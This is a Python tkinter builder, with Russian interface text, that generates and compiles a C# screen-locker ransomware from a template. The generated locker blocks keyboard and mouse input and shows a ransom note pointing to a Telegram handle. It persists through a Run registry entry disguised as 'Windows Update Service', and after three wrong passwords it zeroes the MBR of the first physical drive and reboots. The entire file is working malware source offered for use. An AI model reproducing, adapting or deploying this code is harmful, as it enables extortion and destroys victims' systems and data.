import tkinter as tk
from tkinter import filedialog, messagebox
import subprocess
import os
import tempfile
import sys

# Шаблон C# кода (сюда подставляются данные)
CSHARP_TEMPLATE = r"""
using System;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

namespace RomLocker {
    public class Form1 : Form {
        [DllImport("user32.dll")] private static extern bool BlockInput(bool fBlockIt);
        [DllImport("kernel32.dll", SetLastError = true)] static extern IntPtr CreateFile(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool WriteFile(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToWrite, out uint lpNumberOfBytesWritten, IntPtr lpOverlapped);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool CloseHandle(IntPtr hObject);

        private string correctPassword = "{PASSWORD}";
        private string targetUsername = "@{USERNAME}";
        private int attemptsLeft = 3;
        private Timer timer;
        private TextBox txt;
        private Label lblAttempts;

        public Form1() { InitializeLocker(); AutoStart.Install(); }

        private void InitializeLocker() {
            this.FormBorderStyle = FormBorderStyle.None;
            this.WindowState = FormWindowState.Maximized;
            this.TopMost = true;
            this.BackColor = Color.FromArgb(192, 192, 192);
            this.Cursor = Cursors.Default;
            this.ShowInTaskbar = false;
            BlockInput(true);

            string asciiArt = 
@"+------------------------------------------------------+
| ВАШИ ФАЙЛЫ БЫЛИ ЗАШИФРОВАНЫ                          |
| ХАКЕРСКОЙ ГРУППИРОВКОЙ YEBOK                         |
|                                                      |
| ЛЮБАЯ ПОПЫТКА ОБОЙТИ СИСТЕМУ                         |
| ПРИВЕДЕТ К ПОТЕРЕ СИСТЕМЫ, ИБО                       |
| МЫ СТЕРЕМ ВАШ MBR :)                                 |
|                                                      |
| ТАК ЧТО КИДАЙ ОТКУП В ТГШКУ))                        |
| ПИШИ СЮДА: " + targetUsername + @"                   |
+------------------------------------------------------+";

            Panel panelText = new Panel();
            panelText.BackColor = Color.White;
            panelText.BorderStyle = BorderStyle.Fixed3D;
            Size textSize = TextRenderer.MeasureText(asciiArt, new Font("Consolas", 16, FontStyle.Bold));
            panelText.Size = new Size(textSize.Width + 20, textSize.Height + 20);
            panelText.Location = new Point((this.Width - panelText.Width) / 2, 50);
            this.Controls.Add(panelText);

            Label asciiLabel = new Label();
            asciiLabel.Text = asciiArt;
            asciiLabel.ForeColor = Color.Black;
            asciiLabel.Font = new Font("Consolas", 16, FontStyle.Bold);
            asciiLabel.AutoSize = true;
            asciiLabel.Location = new Point(10, 10);
            panelText.Controls.Add(asciiLabel);

            Label msg = new Label();
            msg.Text = "Введите пароль для восстановления доступа:";
            msg.ForeColor = Color.Black;
            msg.Font = new Font("MS Sans Serif", 12, FontStyle.Bold);
            msg.AutoSize = true;
            msg.Location = new Point((this.Width / 2) - 170, panelText.Bottom + 30);
            this.Controls.Add(msg);

            txt = new TextBox();
            txt.PasswordChar = '*';
            txt.Font = new Font("MS Sans Serif", 14);
            txt.Location = new Point((this.Width / 2) - 100, msg.Bottom + 10);
            txt.Width = 200;
            txt.BorderStyle = BorderStyle.Fixed3D;
            this.Controls.Add(txt);

            lblAttempts = new Label();
            lblAttempts.Text = "Осталось попыток: 3";
            lblAttempts.ForeColor = Color.Maroon;
            lblAttempts.Font = new Font("MS Sans Serif", 10, FontStyle.Bold);
            lblAttempts.AutoSize = true;
            lblAttempts.Location = new Point((this.Width / 2) - 80, txt.Bottom + 10);
            this.Controls.Add(lblAttempts);

            Button btn = new Button();
            btn.Text = "РАЗБЛОКИРОВАТЬ";
            btn.Font = new Font("MS Sans Serif", 10, FontStyle.Bold);
            btn.BackColor = Color.FromArgb(192, 192, 192);
            btn.ForeColor = Color.Black;
            btn.FlatStyle = FlatStyle.System;
            btn.Location = new Point((this.Width / 2) - 100, lblAttempts.Bottom + 20);
            btn.Size = new Size(200, 30);

            btn.Click += (s, e) => {
                if (txt.Text == correctPassword) {
                    BlockInput(false);
                    this.Close();
                } else {
                    attemptsLeft--;
                    if (attemptsLeft > 0) {
                        lblAttempts.Text = $"Осталось попыток: {attemptsLeft}";
                        MessageBox.Show($"Неверный пароль!\nОсталось попыток: {attemptsLeft}", "ОШИБКА", MessageBoxButtons.OK, MessageBoxIcon.Error);
                        txt.Clear();
                    } else {
                        lblAttempts.Text = "СТИРАНИЕ MBR...";
                        lblAttempts.ForeColor = Color.Red;
                        txt.Enabled = false;
                        btn.Enabled = false;
                        timer.Stop();
                        WipeMBR();
                    }
                }
            };
            this.Controls.Add(btn);

            timer = new Timer();
            timer.Interval = 500;
            timer.Tick += (s, e) => { this.Activate(); this.BringToFront(); BlockInput(true); };
            timer.Start();

            this.FormClosing += (s, e) => { if (txt.Text != correctPassword) e.Cancel = true; };
        }

        private static void WipeMBR() {
            IntPtr hDevice = CreateFile(@"\\.\PhysicalDrive0", 0x80000000 | 0x40000000, 3, IntPtr.Zero, 3, 0, IntPtr.Zero);
            if (hDevice == IntPtr.Zero || hDevice == new IntPtr(-1)) return;
            try {
                byte[] zeros = new byte[512];
                uint bytesWritten;
                if (WriteFile(hDevice, zeros, (uint)zeros.Length, out bytesWritten, IntPtr.Zero)) {
                    Process.Start("shutdown", "/r /t 0");
                }
            } finally { CloseHandle(hDevice); }
        }
    }

    public static class AutoStart {
        public static void Install() {
            try {
                string exePath = Application.ExecutablePath;
                string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string hiddenDir = Path.Combine(appData, "Microsoft", "Windows", "System32");
                if (!Directory.Exists(hiddenDir)) Directory.CreateDirectory(hiddenDir);
                string targetPath = Path.Combine(hiddenDir, "{EXENAME}.exe");
                if (!exePath.Equals(targetPath, StringComparison.OrdinalIgnoreCase)) {
                    File.Copy(exePath, targetPath, true);
                    Process.Start(new ProcessStartInfo { FileName = targetPath, UseShellExecute = true, Verb = "runas" });
                    Application.Exit();
                    return;
                }
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true)) {
                    if (key != null) key.SetValue("Windows Update Service", "\"" + targetPath + "\"");
                }
            } catch { }
        }
    }

    static class Program {
        [STAThread]
        static void Main() {
            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);
            Application.Run(new Form1());
        }
    }
}
"""

def build_exe():
    pwd = entry_pwd.get()
    user = entry_user.get()
    exename = entry_name.get()
    iconpath = entry_icon.get()

    if not pwd or not user or not exename:
        messagebox.showerror("Ошибка", "Заполни все поля (Пароль, Ник, Имя EXE)!")
        return

    # Создаем временную папку
    temp_dir = tempfile.mkdtemp()
    cs_file = os.path.join(temp_dir, "locker_source.cs")
    
    # Генерируем код
    cs_code = CSHARP_TEMPLATE.replace("{PASSWORD}", pwd)\
                              .replace("{USERNAME}", user)\
                              .replace("{EXENAME}", exename)

    with open(cs_file, "w", encoding="utf-8-sig") as f:
        f.write(cs_code)

    # Ищем csc.exe
    csc_path = os.path.join(os.environ['WINDIR'], r"Microsoft.NET\Framework64\v4.0.30319\csc.exe")
    if not os.path.exists(csc_path):
        csc_path = os.path.join(os.environ['WINDIR'], r"Microsoft.NET\Framework\v4.0.30319\csc.exe")

    if not os.path.exists(csc_path):
        messagebox.showerror("Ошибка", "Не найден csc.exe (компилятор C#)! Установи .NET Framework.")
        return

    # Формируем команду компиляции
    out_exe = os.path.join(os.getcwd(), f"{exename}.exe")
    cmd = [csc_path, "/target:winexe", f"/out:{out_exe}",
           "/r:System.dll", "/r:System.Windows.Forms.dll", "/r:System.Drawing.dll", cs_file]

    if iconpath and os.path.exists(iconpath):
        cmd.insert(3, f"/win32icon:{iconpath}")

    try:
        # Запускаем компилятор без окна консоли
        startupinfo = subprocess.STARTUPINFO()
        startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        result = subprocess.run(cmd, capture_output=True, text=True, startupinfo=startupinfo)
        
        if os.path.exists(out_exe):
            messagebox.showinfo("Успех", f"Локер собран!\nФайл: {out_exe}\nПароль: {pwd}")
            os.startfile(os.path.dirname(out_exe))
        else:
            messagebox.showerror("Ошибка компиляции", result.stderr)
    except Exception as e:
        messagebox.showerror("Ошибка", str(e))

def select_icon():
    file_path = filedialog.askopenfilename(filetypes=[("Icon Files", "*.ico")])
    if file_path:
        entry_icon.delete(0, tk.END)
        entry_icon.insert(0, file_path)

# Создание окна
root = tk.Tk()
root.title("Rom Locker Builder")
root.geometry("400x350")
root.configure(bg="#2b2b2b")

# Стили
label_font = ("Segoe UI", 10, "bold")
entry_font = ("Segoe UI", 10)

def create_label(text, y):
    lbl = tk.Label(root, text=text, bg="#2b2b2b", fg="#ffffff", font=label_font)
    lbl.place(x=20, y=y)

# Элементы интерфейса
create_label("Пароль для лока:", 20)
entry_pwd = tk.Entry(root, font=entry_font, bg="#404040", fg="#ffffff", insertbackground="white")
entry_pwd.place(x=20, y=45, width=360, height=25)

create_label("Твой Telegram (без @):", 80)
entry_user = tk.Entry(root, font=entry_font, bg="#404040", fg="#ffffff", insertbackground="white")
entry_user.place(x=20, y=105, width=360, height=25)

create_label("Имя EXE (например, Game):", 140)
entry_name = tk.Entry(root, font=entry_font, bg="#404040", fg="#ffffff", insertbackground="white")
entry_name.place(x=20, y=165, width=360, height=25)

create_label("Иконка (.ico):", 200)
entry_icon = tk.Entry(root, font=entry_font, bg="#404040", fg="#ffffff", insertbackground="white")
entry_icon.place(x=20, y=225, width=260, height=25)

btn_icon = tk.Button(root, text="Обзор", command=select_icon, bg="#555555", fg="#ffffff", relief="flat")
btn_icon.place(x=290, y=225, width=90, height=25)

btn_build = tk.Button(root, text="СОБРАТЬ ЛОКЕР", command=build_exe, bg="#4CAF50", fg="#ffffff", font=("Segoe UI", 12, "bold"), relief="flat")
btn_build.place(x=20, y=280, width=360, height=40)

root.mainloop()